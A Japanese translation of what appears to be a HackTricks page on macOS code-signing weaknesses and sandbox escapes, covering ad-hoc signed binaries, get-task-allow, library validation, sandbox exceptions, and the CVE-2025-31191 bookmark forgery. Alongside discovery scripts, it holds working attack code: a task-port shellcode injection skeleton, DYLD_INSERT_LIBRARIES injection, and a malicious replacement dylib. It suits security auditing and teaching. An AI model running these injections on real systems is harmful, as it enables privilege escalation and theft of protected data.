# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOSのコード署名の弱点とサンドボックスからの脱出

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>アドホック署名されたバイナリ

### <span class="translation-source-anchor" id="basic-information"></span>基本情報

**アドホック署名**（`CS_ADHOC`）では、**証明書チェーンのない**コード署名が作成されます。署名対象のコードは引き続きハッシュ化されるため、検証によって改ざんを検出できますが、ほかのコンポーネントが認証できる開発者の身元は提供されません。実行ファイルを置き換えて再署名すると、別のCodeDirectory/CDHashが生成されます。<sup>[[1]](#references)[[4]](#references)</sup>

Apple Silicon搭載のMacでは、すべての実行ファイルに少なくともアドホック署名が必要です。そのため、多くの開発ツール、Homebrewパッケージ、サードパーティ製ユーティリティにアドホック署名が付いています。

### <span class="translation-source-anchor" id="why-this-matters"></span>これが重要な理由

- **検証可能な署名者の身元がない** — パス、アドホック署名の有無、またはピン留めされていない識別子だけを受け入れるチェックでは、バイナリの作成者を特定できません。
- サードパーティ製のアドホック署名バイナリが**特権的な場所**（FDA、デーモン、ヘルパー）にあり、そのファイルまたは親ディレクトリが書き込み可能な場合、優先度の高い標的となります。
- CDHash、designated-requirement、または要件に基づくTCCチェックは、置き換えに**気づきます**。パスベースのポリシーでは気づかない場合があります。再署名後も許可が維持されると決めつけず、実際の要件を確認し、許可を再テストしてください。

### <span class="translation-source-anchor" id="discovery"></span>検出

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>攻撃：バイナリの置き換え

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>デバッグ可能なプロセス（get-task-allow）

### <span class="translation-source-anchor" id="basic-information-1"></span>基本情報

**`com.apple.security.get-task-allow`** エンタイトルメント（または`CS_GET_TASK_ALLOW`フラグ）により、通常ならHardened Runtimeが阻止する場合でも、許可されたデバッガーがプロセスのタスクポートを取得できます。デバッガーがアクセスに成功すると、メモリの読み取り、レジスタの変更、コードの注入、実行の制御が可能になります。<sup>[[3]](#references)</sup>

これは**開発ビルド専用**です。しかし、一部のサードパーティ製バイナリには、このエンタイトルメントが付いたまま本番環境に出荷されています。

> [!CAUTION]
> 本番環境のバイナリに`get-task-allow`が設定されていると、強力な攻撃手段になります。`taskgated`、呼び出し元の身元、サンドボックス、デバッガーのエンタイトルメント、Developer Toolsの認証状況も、特定のクライアントがタスクポートを取得できるかどうかに影響します。`lldb`/`debugserver`と、実際に使用するインジェクターの両方でテストしてください。アタッチに成功すると、注入されたコードは対象のエンタイトルメント、TCC許可、セキュリティコンテキストを引き継いで実行されます。

### <span class="translation-source-anchor" id="discovery-1"></span>検出

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>攻撃：タスクポートへのコード注入

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>ライブラリ検証なし＋DYLD環境変数

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>ランタイムライブラリ検証の解除

プライベートエンタイトルメント **`com.apple.private.security.clear-library-validation`** は、プロセス起動時にライブラリ検証を無効にするものではありません。代わりに、実行中のプロセス自身が `csops(..., CS_OPS_CLEAR_LV, ...)` を呼び出すことを許可します。XNU はその後、呼び出し元がエンタイトルメントを持ち、ハンドラーの追加チェックを満たしている場合に、`CS_REQUIRE_LV | CS_FORCED_LV` をクリアします。そのため、プロセスはライブラリ検証を解除するコードパスに到達して初めて、ライブラリ注入の有効な標的となる場合があります。<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>危険な組み合わせ

バイナリが次の**両方**を持つ場合：<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation`（任意の dylib を読み込む）
- `com.apple.security.cs.allow-dyld-environment-variables`（DYLD 環境変数を受け入れる）

Hardened Runtime によって信頼されていないライブラリと DYLD 環境変数の両方が許可されるため、これはコード注入につながる危険度の高い組み合わせです。起動コンテキストによっては DYLD 変数が除去される場合もあります（保護された実行パスや特権実行パスなど）。そのため、エンタイトルメントの組み合わせを無条件に有効と見なさず、実際の起動方法を確認してください。

### <span class="translation-source-anchor" id="discovery-2"></span>検出

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>攻撃：DYLD_INSERT_LIBRARIES による注入

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>サンドボックスの一時的な例外

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>サンドボックスを弱体化させる仕組み

サンドボックスの一時的な例外（`com.apple.security.temporary-exception.*`）は、App Sandbox に抜け穴を作ります。<sup>[[2]](#references)</sup>

| 例外 | 許可される操作 |
|---|---|
| `temporary-exception.mach-lookup.global-name` | システム全体の XPC/Mach サービスへの接続 |
| `temporary-exception.files.absolute-path.read-write` | アプリのコンテナ外にあるファイルの読み書き |
| `temporary-exception.iokit-user-client-class` | IOKit ユーザークライアント接続を開く |
| `temporary-exception.shared-preference.read-only` | ほかのアプリの環境設定を読み取る |
| `temporary-exception.files.home-relative-path.read-write` | `~` を基準とするパスへのアクセス |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach ルックアップの例外＝サンドボックス脱出の足がかり

最も危険な例外は**mach-lookup**です。サンドボックス化されたアプリが特権デーモンと通信できてしまいます:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>攻撃: Mach-Lookupを介したサンドボックス脱出

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>コード署名の検証はXPCクライアントの完全性を保証しない

XPCサービスは、監査トークンからコード署名状態を抽出し、Appleの**プラットフォームバイナリ**、または`CS_REQUIRE_LV`/`CS_FORCED_LV`を備えたクライアントを受け入れることで、接続を認証する場合があります。これらの検査で分かるのは実行ファイルと選択されたプロセスフラグであり、現在のアドレス空間に信頼できるコードしか含まれていないことの証明にはなりません。ImageCaptureサービスを対象とした調査では、`/bin/ls`のような注入可能なAppleバイナリが、`DYLD_INSERT_LIBRARIES`を通じて攻撃者のdylibを読み込み、プラットフォームクライアントとして接続できることが示されました。その後、ライブラリ検証フラグを確認する対策も回避されましたが、AppleはmacOS 15でサービスに非公開の認可エンタイトルメントを要求するよう変更しました。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>攻撃者視点での監査ワークフロー

1. `listener:shouldAcceptNewConnection:`（または同等の低レベルXPCハンドラー）をリバースエンジニアリングし、`isPlatformBinary`、`kSecCodeInfoFlags`、`CS_PLATFORM_BINARY`、`CS_REQUIRE_LV`、`CS_FORCED_LV`だけに基づいて判断している箇所を特定します。
2. そのプロトコルで通信できるApple署名済みクライアントを列挙し、Hardened Runtimeとエンタイトルメントを調べます。プラットフォーム署名だけでは、DYLDインジェクションが阻止される証拠にはなりません。
3. 候補を**対象のmacOSビルド**でテストします。コンストラクターからdylibが読み込まれる場合は、そのコンストラクターからサービスに接続し、監査トークンが受け入れられたプラットフォームプロセスのものになるようにします。
4. ベンダーのパッチはすべて再テストします。同じ認可判断に変更可能なプロセス状態フラグを追加するだけでは、混乱した代理人のプリミティブを取り除けない可能性があります。

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> DYLDの挙動、AMFIポリシー、サービス側の検査はmacOSのリリースごとに変化します。完全にパッチ適用済みのホストで失敗しても、脆弱なリリースで同じ攻撃チェーンが失敗したことの証明にはなりません。

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>セキュリティスコープ付きブックマークの偽造（CVE-2025-31191）

セキュリティスコープ付きブックマークを使うと、ユーザーが選択したファイルを次回以降の起動でも使えます。サンドボックス拡張は起動時にひも付けられるため、`ScopedBookmarkAgent`がそれを検証し、長期間有効なHMAC認証付きブックマークを作成します。アプリが後でそのブックマークを提示すると、エージェントが検証し、新しいサンドボックス拡張を発行します。署名シークレットはログインキーチェーンに保存され、バンドル識別子を使ってアプリごとのキーが導出されます。<sup>[[7]](#references)</sup>

影響を受けるシステムでは、キーチェーンのACLにより、信頼されていないプロセスが`com.apple.scopedbookmarksagent.xpc`のシークレットを**読み取る**ことは阻止されていましたが、削除は阻止されていませんでした。侵害されたサンドボックス化アプリは、アイテムを既知のシークレットと攻撃者が制御するACLで置き換え、アプリ固有のHMACキーを導出し、書き込み可能なコンテナ内のブックマークplistにエントリを偽造して、`ScopedBookmarkAgent`にそれらをファイルアクセス拡張と交換させることができました。これにより、セキュリティスコープ付きブックマークを使用するあらゆるサンドボックス化アプリが、追加のファイル選択操作なしに任意ファイルアクセスを可能にするサンドボックス脱出の足掛かりとなりました。Appleは2025年3月31日のセキュリティアップデートでこの問題を修正しました。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>トリアージと攻撃チェーン

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

脆弱なホストでの攻撃手順は次のとおりです:

1. 永続的なセキュリティスコープ付きブックマークを使用するサンドボックス化アプリ内でコード実行を獲得します。
2. エージェントのキーチェーン署名項目を、既知の秘密値と制限の緩いACLを持つものに置き換える。
3. `HMAC-SHA256(key=known_secret, data=bundle_id)`を計算し、アプリの書き込み可能なブックマークストア内にある有用なパスを指すブックマークを偽造する。
4. アプリケーションの通常のブックマーク解決処理を実行し、`ScopedBookmarkAgent`にサンドボックス拡張を返させる。
5. 新たに得たファイルアクセス権を使って、そのユーザーが利用できるサンドボックス外の実行先またはデータ保存先を上書きする。

これは**修正済みバージョンを対象とする手法**です。信頼境界の理解や未修正システムの評価に利用し、現行リリースにも当てはまるものと想定しないでください。現在のテストでは、ブックマークの解析、IDのひも付け、キーチェーン項目のライフサイクル、エージェントに関する混乱した代理人の挙動に重点を置いてください。

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Appleの非公開エンタイトルメント

### <span class="translation-source-anchor" id="what-they-are"></span>概要

`com.apple.private.*`で始まるエンタイトルメントは、非公開の機能を示します。**エンタープライズ署名、MDM、またはApp Store以外での配布によって、それらが許可されると推測してはいけません。** macOSでは、制限付きエンタイトルメントを使用するにはプロビジョニングプロファイルでの許可が必要です。一部の公開App SandboxおよびHardened Runtimeエンタイトルメントには制限がありません。`codesign`で表示されるキーは申告であり、プロビジョニングによる許可や、保護された操作が成功することの証拠ではありません。<sup>[[8]](#references)</sup>

機能ごとの前提条件と、デバッガー側およびターゲット側のエンタイトルメントの違いについては、[危険なエンタイトルメントのカタログ](macos-dangerous-entitlements.md)を参照してください。

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>危険な非公開エンタイトルメント

| エンタイトルメント | 機能 |
|---|---|
| `com.apple.private.tcc.manager` | TCCデータベースの完全な読み書き |
| `com.apple.private.tcc.allow` | 特定のTCCサービスへのアクセス |
| `com.apple.private.security.no-sandbox` | サンドボックスなしで実行 |
| `com.apple.private.iokit` | IOKitドライバへの直接アクセス |
| `com.apple.private.kernel.\*` | カーネルインターフェースへのアクセス |
| `com.apple.private.xpc.launchd.job-label` | launchdジョブの登録・管理 |
| `com.apple.rootless.install` | SIPで保護されたパスへの書き込み |

### <span class="translation-source-anchor" id="discovery-3"></span>検出

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>カスタムサンドボックスプロファイル（SBPL）

### <span class="translation-source-anchor" id="what-they-are-1"></span>概要

バイナリには、SBPL（Seatbelt Profile Language）で記述された**カスタムサンドボックスプロファイル**を含めることができます。これらのプロファイルは、デフォルトのApp Sandboxより制限を厳しくすることも、**緩くすること**もできます。

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>カスタムプロファイルの監査

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>書き込み可能なLibraryパス

### <span class="translation-source-anchor" id="what-they-are-2"></span>概要

バイナリが、現在のユーザーが**書き込み可能な**パスから動的ライブラリを読み込む場合、そのライブラリは悪意のあるコードに置き換えられる可能性があります。

### <span class="translation-source-anchor" id="discovery-4"></span>検出

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>攻撃：Dylibの置き換え

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Apple Developer — コード署名ガイド](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — アプリサンドボックス](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — エンタイトルメント](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h`（`CS_OPS_*`操作と`CLEAR_LV_ENTITLEMENT`）](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c`（`csops` / `CS_OPS_CLEAR_LV`ハンドラー）](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [macOSサンドボックス脱出の新時代：見過ごされてきた攻撃対象領域を掘り下げ、10件以上の新たな脆弱性を発見](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [CVE-2025-31191 の分析：macOS のセキュリティスコープ付きブックマークを利用したサンドボックス脱出](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125：コード署名の仕組み：プロビジョニングプロファイル](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
